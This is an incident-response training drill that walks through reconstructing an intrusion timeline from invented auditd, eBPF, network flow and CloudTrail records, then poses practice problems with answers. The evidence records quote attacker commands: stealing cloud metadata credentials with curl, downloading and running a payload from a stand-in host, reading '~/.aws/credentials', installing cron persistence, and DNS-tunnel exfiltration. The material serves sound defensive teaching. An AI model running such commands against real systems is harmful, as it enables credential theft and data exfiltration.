## Drill: One Timeline From Three Raw Sources

### Advance Organizer

**Goal.** Turn an unlabeled pile of host, cloud and network records into a sourced timeline that names the entry point and root cause, and says plainly what you don't know.

**Refreshers.**

- **Root cause versus entry point:** the entry point is where the attacker got in, and the root cause is the weakness that let them.
- **Beaconing:** automated call-backs show a steady median gap between connections, with little variation (jitter) around it.
- **Volume and rarity:** unusual byte counts, or destinations that few hosts contact, point to where data may have left.

**When to use this.** Use it when an intrusion is active or recent and no single log tells the whole story.

**Two new tools.**

An **evidence-linked timeline artifact** is a table in which every row has:

1. a corrected UTC time
2. an actor, action and target
3. an evidence grade: **Observed** (a record states it), **Inferred** (you reasoned to it) or **Unknown**
4. a pointer to the raw record
5. a link to an earlier row, with the **pivot key** (the shared value, such as a PID or access key ID, that joins them)

A **gap statement** is a written unknown with four parts: what you don't know, why you can't see it, what would settle it, and what you will assume for safety in the meantime.

> [!question] Entry Prediction  
> Your records show: a web app spawned a shell; `curl` requested the server's cloud credential address; that server's cloud role was later used from an outside IP; a second role was assumed; a backup bucket's policy was read. Logging of individual file reads was off.
>
> A teammate writes: *"The attacker exploited command injection in the search form, stole the credentials, and downloaded the backups."* Which parts can you defend?

> [!check]- Answer & Why
>
> - **Defensible:** the web app spawned a shell, and the role's credentials were used from outside.
> - **Inferred:** the `curl` command is how the credentials were stolen. It fits, but no record shows the response or where it went.
> - **Unsupported:** "command injection in the search form". No record shows any web request.
> - **Unknown:** "downloaded the backups". The log that would show downloads was off.
>
> The sentence reads well because guesses fill its holes. Readers can't tell which words came from records, so they may fix the search form and leave the real flaw open.

### Conceptual Why + Worked Example

#### The procedure and why each step exists

| Step | Do this | Why it works |
| --- | --- | --- |
| 1. Fix clocks | Convert to UTC and correct measured skew | A wrong clock can put an effect before its cause |
| 2. Normalize | Map each record to actor, action, target, time, pointer | Different log formats become comparable |
| 3. Anchor | Pick one record you trust that is clearly wrong | Gives the search a fixed starting point |
| 4. Trace back | Ask what had to happen for this record to exist | Leads toward the entry point |
| 5. Trace forward | Follow PIDs, sockets and issued keys | Measures the blast radius (what the attacker could reach) |
| 6. Grade links | Mark each join strong or weak, then grade each claim | Stops coincidences from posing as causes |
| 7. State gaps | Write each unknown in four parts | Tells responders what is still open |

Collecting more logs doesn't replace step 2. A new source with no corrected time and no shared key adds candidate rows, not links.

#### The raw bundle

All records are invented and trimmed. Server `web-1` has private address `10.0.2.15` and normally reaches the internet as `198.51.100.20`. The team measured its clock as **4 seconds fast** (±1 s). The date is 2026-12-20.

**Host records.** `auditd` is the Linux audit recorder. Lines sharing the number after the colon describe one event.

```text
H1  type=SYSCALL msg=audit(1797736449.000:9041): syscall=59 success=yes ppid=812 pid=4410
      auid=4294967295 uid=1001 ses=4294967295 comm="sh" exe="/usr/bin/dash"
    type=EXECVE  msg=audit(1797736449.000:9041): argc=3 a0="sh" a1="-c"
      a2=69643B20756E616D65202D61
    (PID 812 = node, the web app, running as user 1001)
```

The later host records come from an eBPF sensor (a small kernel hook that reports events). Times are on the host clock.

```text
H2  03:14:45  pid=4426 ppid=4425(sh, child of 812)  curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role
H3  03:15:05  pid=4430 ppid=4429(sh, child of 812)  curl -so /tmp/.u https://cdn-sync.example.net/a
H4  03:15:06  pid=4431 ppid=4429                    exec /tmp/.u
H5  03:15:07  pid=4431  connect 10.0.2.15:49812 -> 203.0.113.50:443
H6  03:15:09  pid=4433 ppid=4431                    crontab /tmp/.c   (file watch: user's crontab written)
```

**Network records** (already on accurate UTC):

```text
N1  03:15:01  resolver  client=10.0.2.15  cdn-sync.example.net A -> 203.0.113.50
N2  03:15:03  flow+TLS  10.0.2.15:49812 -> 203.0.113.50:443  SNI=cdn-sync.example.net  out=2100 in=1400
N3  repeats at 03:16:04, 03:17:03, 03:18:03, 03:19:05, 03:20:03, 03:21:03  (~2100 bytes out each)
```

**Cloud records** come from CloudTrail, AWS's log of API (service request) calls, on accurate UTC:

```text
C1  03:17:30  GetCallerIdentity  key=ASIAEXAMPLEWEB1  role=web-app-role/i-0a1b2c3d  src=203.0.113.50
C2  03:18:10  ListBuckets        key=ASIAEXAMPLEWEB1  src=203.0.113.50
C3  03:19:00  AssumeRole backup-reader  key=ASIAEXAMPLEWEB1  issued=ASIAEXAMPLEBKP2  src=203.0.113.50
C4  03:20:15  GetBucketPolicy records-backup  key=ASIAEXAMPLEBKP2  src=203.0.113.50
```

#### Working it, with reasons

**Clocks.** H1's number counts seconds since 1970 and reads 03:14:09 on the host. Subtract 4 to get **03:14:05**. Apply the same correction to H2 through H6.

**Decoding.** auditd has no way to escape special characters, so a string containing even a space gets hex-encoded in full. Each pair of hex digits is one character, so `a2` reads `id; uname -a`. These commands ask "who am I, and what system is this?" [manpages.ubuntu.com](https://manpages.ubuntu.com/manpages/resolute/man7/laurel-about.7.html)

**Login identity.** An unset `auid` appears as 4294967295, which is usual for services started at boot. This fits a command launched by the web service, not typed in a person's login session. [nhimg](https://nhimg.org/linux-auditd-record-types-reference)

**Anchor: C1.** A role session named for this server's instance ID (`i-0a1b2c3d`) is calling from `203.0.113.50`, which is not the server's address. The credential belongs to `web-1`, but something else is using it.

**Trace back.** `203.0.113.50` is the pivot to N1, N2 and H5. The source port `49812` ties N2 to PID 4431. Its parent chain leads through `sh` 4429 to `node` 812. This is the process-tree method from your earlier drill, applied across sources.

**Check the rhythm.** The gaps from N2 through N3 are 61, 59, 60, 62, 58 and 60 seconds. The median is 60. The distances from 60 are 1, 1, 0, 2, 2 and 0, so their median (the jitter) is 1 second. This is automated call-back behavior.

**Trace forward.** C3 issues key `...BKP2`, and C4 uses it. That issued-key match is a strong link, the same role-chain walk you coded earlier.

#### The finished artifact

| # | UTC | Actor → action → target | Grade | Evidence | Link (pivot) |
| --- | --- | --- | --- | --- | --- |
| 1 | 03:14:05 | `node` → shell running `id; uname -a` → `web-1` | Observed | H1 | start of visible chain |
| 2 | 03:14:41 | `curl` → requested role credentials → metadata service | Observed (request only) | H2 | ancestry to PID 812 |
| 3 | 03:15:01 | `curl` → downloaded `/tmp/.u` → from `203.0.113.50` | Observed command, inferred success | H3, N1 | domain name |
| 4 | 03:15:02 | `/tmp/.u` started | Observed | H4 | path, ancestry |
| 5 | 03:15:03 onward | PID 4431 → connected about every 60 s → `203.0.113.50:443` | Observed (first link to PID), inferred same program for repeats | H5, N2, N3 | five-tuple, destination |
| 6 | 03:15:05 | PID 4431's child → installed scheduled job → user crontab | Observed | H6 | parent PID |
| 7 | 03:17:30 | outside caller → used `web-1`'s role | Observed | C1 | instance ID, IP |
| 8 | 03:17:30 | credentials were taken by row 2's request | **Inferred** | H2, C1 | role name, 169 s apart |
| 9 | 03:18:10 to 03:20:15 | caller → listed buckets, assumed `backup-reader`, read bucket policy | Observed | C2–C4 | access key IDs |
| 10 | after 03:19:00 | object reads from `records-backup` | **Unknown** | none | n/a |

Row 8 stays inferred because `/tmp/.u` could also have requested the credentials itself. That would start no new program, so no exec record would appear.

```mermaid
flowchart TD
    U["UNKNOWN: which request and which flaw"] -.-> A["node PID 812, web app"]
    A -->|"observed: ancestry"| B["shell: id and uname"]
    A -->|"observed: ancestry"| C["curl to metadata service"]
    A -->|"observed: ancestry"| D["/tmp/.u PID 4431"]
    D -->|"observed: socket"| E["203.0.113.50 port 443"]
    D -->|"observed: ancestry"| F["crontab installed"]
    C -.->|"inferred: theft path"| G["web-app-role used from outside"]
    G -->|"observed: issued key"| H["backup-reader session"]
    H -.-> I["UNKNOWN: objects read?"]
```

Solid arrows are record-backed joins. Dotted arrows are inference or open questions.

#### Entry point, root cause and gaps

- **Entry point (Inferred):** the public web application. Its process is the earliest one seen doing attacker work.
- **Root cause of entry (Unknown):** the flaw itself.
- **Weakness that widened the damage (Observed):** `web-app-role` was permitted to assume `backup-reader`. C3 succeeded.

**Gap 1.** We don't know which request or flaw made `node` run a shell, because the bundle has no web request logs or code review. Access logs plus the handler's source would settle it. Until then, treat the whole application as vulnerable.

**Gap 2.** We don't know whether backup objects were read. By default, CloudTrail trails do not log data events (object-level operations such as downloads), and they were off here. Storage access logs, if enabled, could settle it. Until then, plan as if the data was read. [aws.amazon.com](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/logging-data-events-with-cloudtrail.html?tag=techyorker00-20)

**Why not just guess?** A best guess is useful as a **hypothesis**: label it and pair it with a query that could disprove it. It is harmful as a timeline row, because later readers treat rows as facts. "Plan as if the data was read" is a safety decision. "The data was read" is a finding, and you don't have it.

### Faded Example

Server `etl-2`, same method. Fill the four blanks marked **(?)**.

```text
F1  flow        11:00:24  192.0.2.99:51514 -> etl-2:22          (accurate UTC)
H1  USER_LOGIN  11:01:55  auid=1004 (jdoe) ses=77 addr=192.0.2.99 res=success   (host clock)
H2  EXECVE      11:03:00  auid=1004 ses=77 a0="bash" a1="-c"                    (host clock)
                          a2=636174207E2F2E6177732F63726564656E7469616C73
C1  11:02:40  GetCallerIdentity  key=AKIAEXAMPLEETL7  user=etl-svc  src=192.0.2.99
C2  11:03:05  CreateAccessKey for user report-bot  key=AKIAEXAMPLEETL7  issued=AKIAEXAMPLENEW3
```

Hex help: `20` space, `2E` `.`, `2F` `/`, `7E` `~`, and `61` onward is `a`, `b`, `c` and so on.

| Item | Your entry |
| --- | --- |
| Command in H2 | **(?)** |
| Host clock offset, and H2's true time | **(?)** |
| Grade of "C1's key came from H2's file read", and how to confirm | **(?)** |
| Gap statement for root cause | **(?)** |
| Entry point | Observed: SSH login as `jdoe` from `192.0.2.99` |
| Persistence | Observed: new key for `report-bot` (C2) |

> [!question] Complete the four blanks  
> Also explain what a plain sort by the printed times would get wrong.

> [!check]- Answer & Why
>
> - **Command:** `cat ~/.aws/credentials`, which prints a stored cloud key file.
> - **Offset:** F1 starts at 11:00:24 and the host logs the login at 11:01:55, a difference of 91 s. Allowing about 1 s to log in, the host is about **90 s fast**. H2's true time is **11:01:30**. The one-second login delay is an estimate, so don't order events a few seconds apart with it.
> - **Link:** **Inferred.** The audit record shows the command, not the file's contents. Confirm that the file holds key ID `AKIAEXAMPLEETL7`. A different ID would disprove the link.
> - **Gap:** We don't know how the person at `192.0.2.99` obtained access as `jdoe`, because the bundle shows only a successful login. Authentication history, the login method, and jdoe's device and key handling would help settle it. Until then, treat all of jdoe's credentials as exposed.
> - **Naive sort:** it puts the key's use (11:02:40) before the file read (11:03:00), which would wrongly rule out the file as the source.

### Boundary Conditions & Failure Modes

**Time-only joins.** Suppose a server handles 1,800 web requests per hour, or 0.5 per second. A window of ±2 s spans 4 s and holds about $0.5 \times 4 = 2$ requests. Time alone can't pick the guilty one. You need a request ID or another shared key. Requests relayed by a load balancer (a traffic distributor) may also hide the original address.

**Blind sources.** Before writing "nothing happened", ask whether that source could have seen it.

- AWS flow logs omit traffic to and from `169.254.169.254`, the metadata address. [aws.amazon.com](https://docs.aws.amazon.com/vpc/latest/userguide/flow-logs-limitations.md)
- They also omit instance queries to the Amazon DNS server. [aws.amazon.com](https://docs.aws.amazon.com/us_us/vpc/latest/userguide/flow-logs-limitations.html)
- CloudTrail typically delivers within about 5 minutes on average, with no guarantee. In a streaming pipeline, order by event time and mark the newest minutes provisional. [aws.amazon.com](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/get-and-view-cloudtrail-log-files.html)
- Host sensors can drop events under load, and an attacker with root can edit local logs. Prefer copies already shipped off the host.

**Shared identities.** One public address or access key may serve many machines. Such a join is weak until something narrower confirms it.

**Acting on the timeline.** **Containment** means cutting off the attacker's ability to act.

> [!question] Containment rehearsal  
> In the worked example, a manager says: "Terminate `web-1` now." What breaks, and what would you do instead?

> [!check]- Answer & Why  
> Terminating destroys running memory and possibly disk evidence. It also leaves the copied cloud credentials usable from `203.0.113.50`.
>
> A defensible order:
>
> 1. **Block the attacker's traffic** at a layer that breaks live connections. A security group (the instance firewall) may not: it keeps allowing tracked connections until they time out, while a network ACL (subnet filter) can interrupt them. A network ACL affects the whole subnet, so write the rule narrowly.
> 2. **Revoke sessions** for both `web-app-role` and `backup-reader`, since each role is separate. A session obtained after the revocation is not covered, so also close the path to new ones.
> 3. **Capture** memory and disk.
> 4. **Remove** the cron job and payload, fix the flaw and role permission, then rebuild.  
>    [aws.amazon.com](https://docs.aws.amazon.com/en_eu/AWSEC2/latest/UserGuide/security-group-connection-tracking.md)[aws.amazon.com](https://docs.aws.amazon.com/console/iam/immediate-session-revoke)  
>    Expect legitimate users of those roles to be interrupted. Tell their owners.

### Exit Check (Unassisted Problem & Transfer)

Work without looking back.

Server `app-3` (`10.0.4.7`). The host clock is verified accurate. Today is 2026-12-20. Host process and file-write logs are kept for 7 days.

```text
A  13:00:05  pid=5122 ppid=1     udp 10.0.4.7:40111 -> 10.0.0.2:53
B  13:00:01  pid=5122 ppid=5120  exec python3 /var/tmp/.c.py
C  13:00:05–13:10:05  resolver: client 10.0.4.7:40111, 900 TXT queries,
     each <60 unique hex chars>.t.example.org ; no other host queried this domain in 30 days
D  13:00:01  pid=5120 ppid=701(cron)  sh -c "python3 /var/tmp/.c.py &"
E  file /etc/cron.d/logrotate-extra (writable only by root): "0 * * * * root python3 /var/tmp/.c.py &"
     last-modified 2026-12-09 22:14
F  13:12  cloud search for this server's role used from other addresses: 0 results
```

> [!question] Unassisted problem  
> Produce (1) a graded, linked timeline, (2) the entry point and root cause, (3) how many bytes the query labels could carry, and (4) at least two gap statements.

> [!check]- Answer & Why  
> **Timeline**
>
| UTC | Event | Grade | Evidence and pivot |
| --- | --- | --- | --- |
| 12-09 22:14 | cron file last changed | Inferred | E. Root can forge file times |
| 13:00:01 | cron started `sh`, which started `python3` | Observed | D, B; parent PIDs |
| 13:00:01 | file E is what triggered this run | Inferred | matching command, on the hour |
| 13:00:05 | PID 5122 sent UDP to the resolver | Observed | A; PID |
| 13:00:05–13:10:05 | 900 unique queries from that socket | Observed | C; address and source port 40111 |
| same | DNS tunneling (data carried inside query names) | Inferred | unique hex labels, rare domain |
>
> `ppid=1` in A doesn't contradict B. The shell exited after starting a background program, so the orphan was reparented.
>
> **Entry point: Unknown. Root cause: Unknown.** The cron file is **persistence** (how the attacker stays), not proof of how they got in. It suggests someone had root when it was written.
>
> **Bytes:** 60 hex characters carry 30 bytes, so $900 \times 30 = 27{,}000$ bytes at most in these labels. That this is stolen data is inferred. If it was compressed first, the original could be larger.
>
> **Gaps**
>
> - We don't know how root access was obtained, because the file's date is older than the 7-day logs. Older off-host, authentication or deployment records could settle it. Until then, don't trust this server's image or credentials.
> - We don't know what data was sent, because we haven't decoded the labels or seen which files PID 5122 read. The labels, the script and file-access evidence could settle it. Until then, treat anything root could read as exposed.
> - We can't rule out cloud misuse from F. Recent events may be undelivered and data events may be off. Repeat the search later and check what is logged.

> [!question] Transfer: a new system  
> A database audit log records logins and table changes but not read queries. An unknown session logged in for 40 minutes and changed nothing. The draft report says: "No customer records were accessed." Rewrite it.

> [!check]- Answer & Why  
> "An unrecognized session was logged in for 40 minutes, and the audit log shows no table changes (Observed). We don't know what it read, because read queries aren't audited. Network byte counts or query statistics, if kept, could narrow this. Until then, we treat every record that account could read as potentially exposed."
>
> The draft turned a blind spot into a reassurance. A missing record counts as evidence only if the source would have recorded the event.

### Retention Anchors

**Decision triggers**

- An effect appears before its cause: check clocks before changing your theory.
- You are about to write "then the attacker...": point to the record or label the claim Inferred.
- You are about to write "no sign of...": check that the source records it, retained it and has delivered it.

**Invariants**

- Every row has a grade and a pointer.
- Every join names its pivot key.
- Every unknown that affects a decision gets a four-part gap statement.

**Error traps**

- Sorting records by time and calling it a timeline.
- Treating persistence or the first visible process as the root cause.
- Filling a gap with a plausible story.
- Destroying the host while its copied credentials still work.
